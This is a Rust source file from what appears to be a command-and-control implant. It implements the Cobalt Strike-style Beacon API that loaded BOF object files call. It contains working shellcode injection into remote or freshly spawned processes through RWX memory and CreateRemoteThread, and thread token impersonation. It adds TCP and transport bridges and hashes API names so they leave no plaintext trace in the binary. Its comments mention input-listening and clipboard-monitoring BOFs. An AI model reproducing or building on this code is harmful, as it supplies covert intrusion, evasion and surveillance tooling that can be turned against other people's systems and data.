//! Beacon API functions callable by BOF (Beacon Object File) object code.
//!
//! These `extern "C"` functions are called directly by BOF object code via
//! the function-pointer map (FunMap).  Each matches the signature declared in
//! Cobalt Strike / Havoc `beacon.h`.
//!
//! Extracted from `coffeeldr.rs`.

use crate::bof_context::{
    BOF_CALLBACK_CHUNK, BOF_CHUNK_SINK_TLS, BOF_CONTEXT_TLS, BOF_OUTPUT_TLS, DataParser,
};

// ── Beacon data-parsing API ────────────────────────────────────────────────

/// `void BeaconDataParse(datap *parser, char *buffer, int size)`
///
/// Initialises a [`DataParser`].  The first 4 bytes of `buffer` are a
/// length prefix consumed here; the usable data starts at offset 4.
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_data_parse(
    parser: *mut DataParser,
    buffer: *const u8,
    size: i32,
) {
    if parser.is_null() || buffer.is_null() {
        return;
    }
    // SAFETY: caller guarantees `parser` is valid and writable.
    let p = unsafe { &mut *parser };
    p.original = buffer;
    // size 不足 4 字节时没有可读的长度前缀：保持空游标，避免 buffer.add(4) 越界指针算术。
    if size < 4 {
        p.buffer = buffer;
        p.length = 0;
        p.size = 0;
        return;
    }
    p.buffer = unsafe { buffer.add(4) };
    p.length = size - 4;
    p.size = size - 4;
}

/// `int BeaconDataInt(datap *parser)`
///
/// Reads a little-endian 32-bit integer and advances the cursor.
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_data_int(parser: *mut DataParser) -> i32 {
    if parser.is_null() {
        return 0;
    }
    let p = unsafe { &mut *parser };
    if p.length < 4 {
        return 0;
    }
    // SAFETY: caller guarantees at least `p.length` readable bytes at `p.buffer`.
    let value = unsafe { std::ptr::read_unaligned(p.buffer.cast::<u32>()) };
    p.buffer = unsafe { p.buffer.add(4) };
    p.length -= 4;
    value as i32
}

/// `short BeaconDataShort(datap *parser)`
///
/// Reads a little-endian 16-bit integer and advances the cursor.
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_data_short(parser: *mut DataParser) -> i16 {
    if parser.is_null() {
        return 0;
    }
    let p = unsafe { &mut *parser };
    if p.length < 2 {
        return 0;
    }
    let value = unsafe { std::ptr::read_unaligned(p.buffer.cast::<u16>()) };
    p.buffer = unsafe { p.buffer.add(2) };
    p.length -= 2;
    value as i16
}

/// `char *BeaconDataExtract(datap *parser, int *size)`
///
/// Reads a 4-byte length prefix followed by that many bytes of data.
/// Returns a pointer to the data (inside the original buffer) and
/// optionally writes the length to `*size`.
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_data_extract(
    parser: *mut DataParser,
    size_out: *mut i32,
) -> *const u8 {
    if parser.is_null() {
        return std::ptr::null();
    }
    let p = unsafe { &mut *parser };
    if p.length < 4 {
        return std::ptr::null();
    }
    let length = unsafe { std::ptr::read_unaligned(p.buffer.cast::<u32>()) } as i32;
    // Defensive check: reject negative or overlong length prefixes.
    if length < 0 || length > p.length - 4 {
        return std::ptr::null();
    }
    p.buffer = unsafe { p.buffer.add(4) };
    let data = p.buffer;
    p.length -= 4;
    p.length -= length;
    p.buffer = unsafe { p.buffer.add(length as usize) };
    if !size_out.is_null() {
        unsafe { *size_out = length };
    }
    data
}

/// `int BeaconDataLength(datap *parser)`
///
/// Returns the number of bytes remaining in the parser.
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_data_length(parser: *mut DataParser) -> i32 {
    if parser.is_null() {
        return 0;
    }
    unsafe { (*parser).length }
}

// ── Beacon output API ──────────────────────────────────────────────────────

/// `void BeaconOutput(int type, char *data, int len)`
///
/// Appends raw bytes to the BOF output buffer.
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_output(_cb_type: i32, data: *const u8, len: i32) {
    if data.is_null() || len <= 0 {
        return;
    }
    let slice = unsafe { std::slice::from_raw_parts(data, len as usize) };
    BOF_OUTPUT_TLS.with(|cell| {
        let ptr = cell.get();
        if !ptr.is_null() {
            // SAFETY: ptr is set by coffee_execute to a valid &mut Vec<u8>.
            unsafe { (*ptr).extend_from_slice(slice) };
        }
    });
}

// The actual `BeaconPrintf` entry point is implemented in C
// (`csrc/bof_printf.c`) because Rust stable does not support defining
// C-variadic functions.  The C shim calls `vsnprintf` and then invokes
// `bof_printf_callback` below to append the formatted result to the
// thread-local BOF output buffer.
//
// The symbol `bof_beacon_printf` is resolved by the COFF loader in
// `resolve_beacon_api` when a BOF imports `BeaconPrintf`.
#[allow(unsafe_code)]
unsafe extern "C" {
    pub(crate) fn bof_beacon_printf(cb_type: i32, fmt: *const u8, ...);
}

/// Callback invoked from the C `bof_beacon_printf` shim after it has
/// formatted the variadic arguments with `vsnprintf`.
#[allow(unsafe_code)]
#[unsafe(no_mangle)]
pub(crate) unsafe extern "C" fn bof_printf_callback(data: *const u8, len: i32) {
    if data.is_null() || len <= 0 {
        return;
    }
    let slice = unsafe { std::slice::from_raw_parts(data, len as usize) };
    BOF_OUTPUT_TLS.with(|cell| {
        let ptr = cell.get();
        if !ptr.is_null() {
            unsafe { (*ptr).extend_from_slice(slice) };
        }
    });
}

// ── Utility APIs ───────────────────────────────────────────────────────────

/// `BOOL toWideChar(char *src, wchar_t *dst, int max)`
///
/// Converts an ASCII/ANSI string to UTF-16LE in-place.
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn to_wide_char(src: *const u8, dst: *mut u16, max: i32) -> i32 {
    if src.is_null() || dst.is_null() || max <= 0 {
        return 0;
    }
    let max = max as usize;
    for i in 0..max {
        let ch = unsafe { *src.add(i) };
        unsafe { *dst.add(i) = ch as u16 };
        if ch == 0 {
            return 1; // TRUE — success
        }
    }
    1 // TRUE
}

// ── Beacon spawn/inject/token APIs ────────────────────────────────────────
//
// These APIs require Win32 process creation, injection, and token
// management.  On Windows they perform real operations; on non-Windows
// they are safe no-ops that return failure to the BOF.

/// `void BeaconGetSpawnTo(BOOL x86, char *buffer, int length)`
///
/// Copies the configured spawn-to binary path (UTF-16LE) into the
/// caller-supplied buffer.  Reads from the thread-local [`BofContext`].
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_get_spawn_to(x86: i32, buffer: *mut u8, length: i32) {
    if buffer.is_null() || length <= 0 {
        return;
    }
    BOF_CONTEXT_TLS.with(|cell| {
        let ctx = cell.get();
        if ctx.is_null() {
            return;
        }
        // SAFETY: ctx was set by set_bof_context to a valid &BofContext.
        let ctx = unsafe { &*ctx };
        let path = if x86 != 0 { &ctx.spawn32 } else { &ctx.spawn64 };
        if let Some(wide) = path {
            let byte_len = wide.len() * 2;
            if byte_len > length as usize {
                return;
            }
            // SAFETY: caller guarantees buffer has at least `length` bytes.
            unsafe {
                std::ptr::copy_nonoverlapping(wide.as_ptr().cast::<u8>(), buffer, byte_len);
            }
        }
    });
}

/// `BOOL BeaconSpawnTemporaryProcess(BOOL x86, BOOL ignoreToken, STARTUPINFO *sInfo, PROCESS_INFORMATION *pInfo)`
///
/// Spawns a sacrificial process for injection.  Uses the spawn-to path from
/// the thread-local [`BofContext`] and calls `CreateProcessW`.
#[cfg(windows)]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_spawn_temporary_process(
    x86: i32,
    _ignore_token: i32,
    si: *mut u8,
    pi: *mut u8,
) -> i32 {
    use windows_sys::Win32::System::Threading::CREATE_NO_WINDOW;

    if si.is_null() || pi.is_null() {
        return 0; // FALSE
    }

    // Read the spawn path from context.
    let mut path: Option<Vec<u16>> = None;
    BOF_CONTEXT_TLS.with(|cell| {
        let ctx = cell.get();
        if ctx.is_null() {
            return;
        }
        let ctx = unsafe { &*ctx };
        path = if x86 != 0 { ctx.spawn32.clone() } else { ctx.spawn64.clone() };
    });

    let Some(mut cmd_line) = path else {
        return 0; // FALSE — no spawn path configured
    };

    // Ensure NUL-terminated.
    if cmd_line.last() != Some(&0) {
        cmd_line.push(0);
    }

    // SAFETY: si and pi point to caller-allocated STARTUPINFOW and
    // PROCESS_INFORMATION structs respectively.  CreateProcessW fills pi.
    let result = unsafe {
        crate::dynapi::create_process_w(
            std::ptr::null(),
            cmd_line.as_mut_ptr(),
            std::ptr::null(),
            std::ptr::null(),
            1, // bInheritHandles = TRUE
            CREATE_NO_WINDOW,
            std::ptr::null(),
            std::ptr::null(),
            si.cast(),
            pi.cast(),
        )
    };

    if result == 0 { 0 } else { 1 }
}

/// Non-Windows stub for `BeaconSpawnTemporaryProcess`.
#[cfg(not(windows))]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_spawn_temporary_process(
    _x86: i32,
    _ignore_token: i32,
    _si: *mut u8,
    _pi: *mut u8,
) -> i32 {
    0 // FALSE
}

/// `void BeaconInjectProcess(HANDLE hProc, int pid, char *payload, int p_len, int p_offset, char *arg, int a_len)`
///
/// Injects shellcode into a running process via `VirtualAllocEx` +
/// `WriteProcessMemory` + `CreateRemoteThread`.
#[cfg(windows)]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_inject_process(
    h_proc: usize,
    pid: i32,
    payload: *const u8,
    p_len: i32,
    p_offset: i32,
    arg: *const u8,
    a_len: i32,
) {
    use windows_sys::Win32::Foundation::CloseHandle;
    use windows_sys::Win32::System::Memory::{MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE_READWRITE};
    use windows_sys::Win32::System::Threading::PROCESS_ALL_ACCESS;

    if payload.is_null() || p_len <= 0 {
        return;
    }
    // 偏移必须落在已分配 payload 范围内，避免负数转 usize 或越界 byte_add 触发指针 UB。
    if p_offset < 0 || (p_offset as usize) >= (p_len as usize) {
        return;
    }

    let mut close_on_exit = false;
    let handle = if h_proc != 0 {
        h_proc as *mut std::ffi::c_void
    } else {
        if pid <= 0 {
            return;
        }
        close_on_exit = true;
        let h = unsafe { crate::dynapi::open_process(PROCESS_ALL_ACCESS, 0, pid as u32) };
        if h.is_null() {
            return;
        }
        h
    };

    // Allocate and write payload.
    let p_size = p_len as usize;
    let p_remote = unsafe {
        crate::dynapi::virtual_alloc_ex(
            handle,
            std::ptr::null(),
            p_size,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        )
    };
    if p_remote.is_null() {
        if close_on_exit {
            unsafe { CloseHandle(handle) };
        }
        return;
    }

    let mut written: usize = 0;
    let ok = unsafe {
        crate::dynapi::write_process_memory(handle, p_remote, payload.cast(), p_size, &mut written)
    };
    if ok == 0 {
        if close_on_exit {
            unsafe { CloseHandle(handle) };
        }
        return;
    }

    // Allocate and write arguments (if any).
    let mut a_remote: *mut std::ffi::c_void = std::ptr::null_mut();
    if !arg.is_null() && a_len > 0 {
        let a_size = a_len as usize;
        a_remote = unsafe {
            crate::dynapi::virtual_alloc_ex(
                handle,
                std::ptr::null(),
                a_size,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE,
            )
        };
        if !a_remote.is_null() {
            unsafe {
                crate::dynapi::write_process_memory(
                    handle,
                    a_remote,
                    arg.cast(),
                    a_size,
                    &mut written,
                );
            };
        }
    }

    // Execute payload via CreateRemoteThread.
    let start = unsafe { p_remote.byte_add(p_offset as usize) };
    unsafe {
        crate::dynapi::create_remote_thread(
            handle,
            std::ptr::null(),
            0,
            Some(std::mem::transmute::<
                *mut std::ffi::c_void,
                unsafe extern "system" fn(*mut std::ffi::c_void) -> u32,
            >(start)),
            a_remote,
            0,
            std::ptr::null_mut(),
        );
    }

    if close_on_exit {
        unsafe { CloseHandle(handle) };
    }
}

/// Non-Windows stub for `BeaconInjectProcess`.
#[cfg(not(windows))]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_inject_process(
    _h_proc: usize,
    _pid: i32,
    _payload: *const u8,
    _p_len: i32,
    _p_offset: i32,
    _arg: *const u8,
    _a_len: i32,
) {
}

/// `void BeaconInjectTemporaryProcess(PROCESS_INFORMATION *pInfo, char *payload, int p_len, int p_offset, char *arg, int a_len)`
///
/// Injects shellcode into a process created by `BeaconSpawnTemporaryProcess`.
#[cfg(windows)]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_inject_temporary_process(
    pi: *const u8,
    payload: *const u8,
    p_len: i32,
    p_offset: i32,
    arg: *const u8,
    a_len: i32,
) {
    if pi.is_null() {
        return;
    }
    // PROCESS_INFORMATION layout: hProcess (isize), hThread (isize), dwProcessId (u32), dwThreadId (u32)
    let h_proc = unsafe { std::ptr::read_unaligned(pi.cast::<isize>()) } as usize;
    // Delegate to BeaconInjectProcess with the handle.
    unsafe {
        beacon_inject_process(h_proc, 0, payload, p_len, p_offset, arg, a_len);
    }
}

/// Non-Windows stub for `BeaconInjectTemporaryProcess`.
#[cfg(not(windows))]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_inject_temporary_process(
    _pi: *const u8,
    _payload: *const u8,
    _p_len: i32,
    _p_offset: i32,
    _arg: *const u8,
    _a_len: i32,
) {
}

/// `void BeaconCleanupProcess(PROCESS_INFORMATION *pInfo)`
///
/// Closes the process and thread handles in a `PROCESS_INFORMATION` struct.
#[cfg(windows)]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_cleanup_process(pi: *mut u8) {
    use windows_sys::Win32::Foundation::CloseHandle;

    if pi.is_null() {
        return;
    }
    // PROCESS_INFORMATION: { hProcess: HANDLE, hThread: HANDLE, ... }
    let h_process = unsafe { std::ptr::read_unaligned(pi.cast::<*mut std::ffi::c_void>()) };
    let h_thread = unsafe {
        std::ptr::read_unaligned(
            pi.add(std::mem::size_of::<*mut std::ffi::c_void>()).cast::<*mut std::ffi::c_void>(),
        )
    };

    if !h_process.is_null() {
        unsafe { CloseHandle(h_process) };
    }
    if !h_thread.is_null() {
        unsafe { CloseHandle(h_thread) };
    }
}

/// Non-Windows stub for `BeaconCleanupProcess`.
#[cfg(not(windows))]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_cleanup_process(_pi: *mut u8) {}

/// `BOOL BeaconIsAdmin(void)`
///
/// Returns `TRUE` (1) if the current process token is elevated.
#[cfg(windows)]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_is_admin() -> i32 {
    use windows_sys::Win32::Foundation::{CloseHandle, FALSE};
    use windows_sys::Win32::Security::{GetTokenInformation, TOKEN_ELEVATION, TokenElevation};
    use windows_sys::Win32::System::Threading::{GetCurrentProcess, OpenProcessToken};

    let mut token: *mut std::ffi::c_void = std::ptr::null_mut();
    // TOKEN_QUERY = 0x0008
    let ok = unsafe { OpenProcessToken(GetCurrentProcess(), 0x0008, &mut token) };
    if ok == FALSE {
        return 0;
    }

    let mut elevation = TOKEN_ELEVATION { TokenIsElevated: 0 };
    let mut ret_len: u32 = 0;
    let ok = unsafe {
        GetTokenInformation(
            token,
            TokenElevation,
            (&raw mut elevation).cast(),
            std::mem::size_of::<TOKEN_ELEVATION>() as u32,
            &mut ret_len,
        )
    };

    unsafe { CloseHandle(token) };

    if ok == FALSE {
        return 0;
    }

    if elevation.TokenIsElevated != 0 { 1 } else { 0 }
}

/// Non-Windows stub for `BeaconIsAdmin`.
#[cfg(not(windows))]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_is_admin() -> i32 {
    0 // FALSE
}

/// `BOOL BeaconUseToken(HANDLE token)`
///
/// Duplicates the given token and impersonates it on the current thread.
#[cfg(windows)]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_use_token(token: usize) -> i32 {
    use windows_sys::Win32::Foundation::FALSE;
    use windows_sys::Win32::System::Threading::SetThreadToken;

    // SetThreadToken(NULL, token) impersonates the token on the calling thread.
    let ok = unsafe { SetThreadToken(std::ptr::null(), token as *mut std::ffi::c_void) };
    if ok == FALSE { 0 } else { 1 }
}

/// Non-Windows stub for `BeaconUseToken`.
#[cfg(not(windows))]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_use_token(_token: usize) -> i32 {
    0 // FALSE
}

/// `void BeaconRevertToken(void)`
///
/// Reverts the current thread to its original process token.
#[cfg(windows)]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_revert_token() {
    use windows_sys::Win32::Security::RevertToSelf;
    unsafe { RevertToSelf() };
}

/// Non-Windows stub for `BeaconRevertToken`.
#[cfg(not(windows))]
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn beacon_revert_token() {}

/// `int32_t SlJobStopRequested(void)`
///
/// 本项目自己的桥接导出：长循环类 BOF（输入监听、剪贴板监听）在每一轮循环
/// 调它，返回 1 表示操作员已请求停止，BOF 应保存现场后返回。
///
/// 之所以是零参数：BOF 运行时并不知道自己挂在哪个 job_id 上，用线程局部
/// 停止标志判断「当前正在跑的 BOF 线程」才自洽。同步执行的 BOF 没有安装
/// 标志，恒返回 0，老 BOF 行为不变。
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn sl_job_stop_requested() -> i32 {
    if crate::bof_context::bof_stop_requested() { 1 } else { 0 }
}

/// `int32_t SlEmitChunk(uint32_t kind, uint32_t seq, uint32_t total, const void *buf, uintptr_t len)`
///
/// 本项目自己的桥接导出：把一段大结果切成若干片，每片包成一条
/// `BOF_CALLBACK_CHUNK` 回调推给输出队列，由 core 侧按 `seq` 重组。
///
/// 线格式（全小端）：`[kind][seq][total][len][bytes]`；外层
/// `callback_type=0x53` 由传输层统一加前缀。
///
/// 返回 0 表示已入队，-1 表示没有分片落点（同步 BOF）、空指针或长度
/// 超出 `u32`。
#[allow(dead_code, unsafe_code)]
pub(crate) unsafe extern "C" fn sl_emit_chunk(
    kind: u32,
    seq: u32,
    total: u32,
    buf: *const u8,
    len: usize,
) -> i32 {
    if len > u32::MAX as usize {
        return -1;
    }
    if buf.is_null() && len > 0 {
        return -1;
    }

    let sink_ptr = BOF_CHUNK_SINK_TLS.with(|cell| cell.get());
    if sink_ptr.is_null() {
        // 同步 BOF 没有共享队列，分片无处可去；按约定返回失败，不 panic。
        return -1;
    }

    let mut payload = Vec::with_capacity(16 + len);
    payload.extend_from_slice(&kind.to_le_bytes());
    payload.extend_from_slice(&seq.to_le_bytes());
    payload.extend_from_slice(&total.to_le_bytes());
    payload.extend_from_slice(&(len as u32).to_le_bytes());
    if len > 0 {
        // SAFETY: 调用方（BOF）保证 buf 指向至少 len 字节可读内存；
        // 上面已挡掉空指针。
        let bytes = unsafe { std::slice::from_raw_parts(buf, len) };
        payload.extend_from_slice(bytes);
    }

    // SAFETY: sink 由 set_bof_chunk_sink 安装，调用方保证其及内部队列在
    // 清除前有效（线程参数持有 Arc）。
    let sink = unsafe { &*sink_ptr };
    // SAFETY: queue 指向线程参数里的 Arc，同样在本线程执行期间有效。
    let queue = unsafe { &*sink.queue };
    match queue.lock() {
        Ok(mut callbacks) => {
            callbacks.push(crate::bof_context::BofCallback {
                callback_type: BOF_CALLBACK_CHUNK,
                payload,
                request_id: sink.request_id,
            });
            0
        }
        Err(_) => -1,
    }
}
/// Resolve a `__imp_Beacon*` or `__imp_toWideChar` symbol name to the
/// corresponding Beacon API function pointer, or `None` if the name is not
/// a known Beacon API.
///
/// 产物里不留 API 明文名：匹配键是 FNV-1a 64 位哈希，所有字面量都在编译期
/// 折叠成 u64 常量，运行期只比较哈希值。符号名字符串只来自 BOF 目标文件。
#[allow(dead_code)]
pub(crate) fn resolve_beacon_api(sym_name: &str) -> Option<u64> {
    // Strip the `__imp_` prefix to get the bare function name.
    let bare = sym_name.strip_prefix("__imp_")?;
    // 每个常量都由 const fn 在编译期求值，字节字面量不会作为明文数据进产物。
    const H_BEACON_DATA_PARSE: u64 = hash_symbol_name(b"BeaconDataParse");
    const H_BEACON_DATA_INT: u64 = hash_symbol_name(b"BeaconDataInt");
    const H_BEACON_DATA_SHORT: u64 = hash_symbol_name(b"BeaconDataShort");
    const H_BEACON_DATA_EXTRACT: u64 = hash_symbol_name(b"BeaconDataExtract");
    const H_BEACON_DATA_LENGTH: u64 = hash_symbol_name(b"BeaconDataLength");
    const H_BEACON_OUTPUT: u64 = hash_symbol_name(b"BeaconOutput");
    const H_BEACON_PRINTF: u64 = hash_symbol_name(b"BeaconPrintf");
    const H_BEACON_GET_SPAWN_TO: u64 = hash_symbol_name(b"BeaconGetSpawnTo");
    const H_BEACON_SPAWN_TEMP: u64 = hash_symbol_name(b"BeaconSpawnTemporaryProcess");
    const H_BEACON_INJECT_PROCESS: u64 = hash_symbol_name(b"BeaconInjectProcess");
    const H_BEACON_INJECT_TEMP: u64 = hash_symbol_name(b"BeaconInjectTemporaryProcess");
    const H_BEACON_CLEANUP_PROCESS: u64 = hash_symbol_name(b"BeaconCleanupProcess");
    const H_BEACON_IS_ADMIN: u64 = hash_symbol_name(b"BeaconIsAdmin");
    const H_BEACON_USE_TOKEN: u64 = hash_symbol_name(b"BeaconUseToken");
    const H_BEACON_REVERT_TOKEN: u64 = hash_symbol_name(b"BeaconRevertToken");
    const H_SL_JOB_STOP_REQUESTED: u64 = hash_symbol_name(b"SlJobStopRequested");
    const H_SL_EMIT_CHUNK: u64 = hash_symbol_name(b"SlEmitChunk");
    const H_SL_TCP_LISTEN: u64 = hash_symbol_name(b"SlTcpListen");
    const H_SL_TCP_PORT: u64 = hash_symbol_name(b"SlTcpPort");
    const H_SL_TCP_ACCEPT: u64 = hash_symbol_name(b"SlTcpAccept");
    const H_SL_TCP_OPEN: u64 = hash_symbol_name(b"SlTcpOpen");
    const H_SL_TCP_SEND: u64 = hash_symbol_name(b"SlTcpSend");
    const H_SL_TCP_RECV: u64 = hash_symbol_name(b"SlTcpRecv");
    const H_SL_TCP_SHUTDOWN: u64 = hash_symbol_name(b"SlTcpShutdown");
    const H_SL_TCP_CLOSE: u64 = hash_symbol_name(b"SlTcpClose");
    const H_SL_TRANSPORT_SEND: u64 = hash_symbol_name(b"SlTransportSend");
    const H_SL_TRANSPORT_RECV: u64 = hash_symbol_name(b"SlTransportRecv");
    const H_TO_WIDE_CHAR: u64 = hash_symbol_name(b"toWideChar");

    let addr: u64 = match hash_symbol_name(bare.as_bytes()) {
        // 数据解析类
        H_BEACON_DATA_PARSE => beacon_data_parse as *const () as u64,
        H_BEACON_DATA_INT => beacon_data_int as *const () as u64,
        H_BEACON_DATA_SHORT => beacon_data_short as *const () as u64,
        H_BEACON_DATA_EXTRACT => beacon_data_extract as *const () as u64,
        H_BEACON_DATA_LENGTH => beacon_data_length as *const () as u64,
        // 输出类
        H_BEACON_OUTPUT => beacon_output as *const () as u64,
        H_BEACON_PRINTF => bof_beacon_printf as *const () as u64,
        // 进程派生 / 注入类
        H_BEACON_GET_SPAWN_TO => beacon_get_spawn_to as *const () as u64,
        H_BEACON_SPAWN_TEMP => beacon_spawn_temporary_process as *const () as u64,
        H_BEACON_INJECT_PROCESS => beacon_inject_process as *const () as u64,
        H_BEACON_INJECT_TEMP => beacon_inject_temporary_process as *const () as u64,
        H_BEACON_CLEANUP_PROCESS => beacon_cleanup_process as *const () as u64,
        // 令牌类
        H_BEACON_IS_ADMIN => beacon_is_admin as *const () as u64,
        H_BEACON_USE_TOKEN => beacon_use_token as *const () as u64,
        H_BEACON_REVERT_TOKEN => beacon_revert_token as *const () as u64,
        // 本项目桥接导出
        H_SL_JOB_STOP_REQUESTED => sl_job_stop_requested as *const () as u64,
        H_SL_EMIT_CHUNK => sl_emit_chunk as *const () as u64,
        // TCP 桥接：句柄是当前 BOF 线程私有的整数，socket 由 agent 侧统一管理。
        H_SL_TCP_LISTEN => crate::bof_net::sl_tcp_listen as *const () as u64,
        H_SL_TCP_PORT => crate::bof_net::sl_tcp_port as *const () as u64,
        H_SL_TCP_ACCEPT => crate::bof_net::sl_tcp_accept as *const () as u64,
        H_SL_TCP_OPEN => crate::bof_net::sl_tcp_open as *const () as u64,
        H_SL_TCP_SEND => crate::bof_net::sl_tcp_send as *const () as u64,
        H_SL_TCP_RECV => crate::bof_net::sl_tcp_recv as *const () as u64,
        H_SL_TCP_SHUTDOWN => crate::bof_net::sl_tcp_shutdown as *const () as u64,
        H_SL_TCP_CLOSE => crate::bof_net::sl_tcp_close as *const () as u64,
        // BOF 复用的 KCP lane 收发（走 2590 屏幕 UDP socket）。
        H_SL_TRANSPORT_SEND => crate::bof_transport::sl_transport_send as *const () as u64,
        H_SL_TRANSPORT_RECV => crate::bof_transport::sl_transport_recv as *const () as u64,
        // 工具类
        H_TO_WIDE_CHAR => to_wide_char as *const () as u64,
        _ => return None,
    };
    Some(addr)
}

/// FNV-1a 64 位。只用于把符号名折叠为匹配键：调用点都是 const 上下文，
/// 名字字面量在编译期折叠为整数，不进入产物的只读数据。
pub(crate) const fn hash_symbol_name(bytes: &[u8]) -> u64 {
    let mut hash: u64 = 0xcbf2_9ce4_8422_2325;
    let mut i = 0usize;
    while i < bytes.len() {
        hash ^= bytes[i] as u64;
        hash = hash.wrapping_mul(0x0000_0100_0000_01b3);
        i += 1;
    }
    hash
}
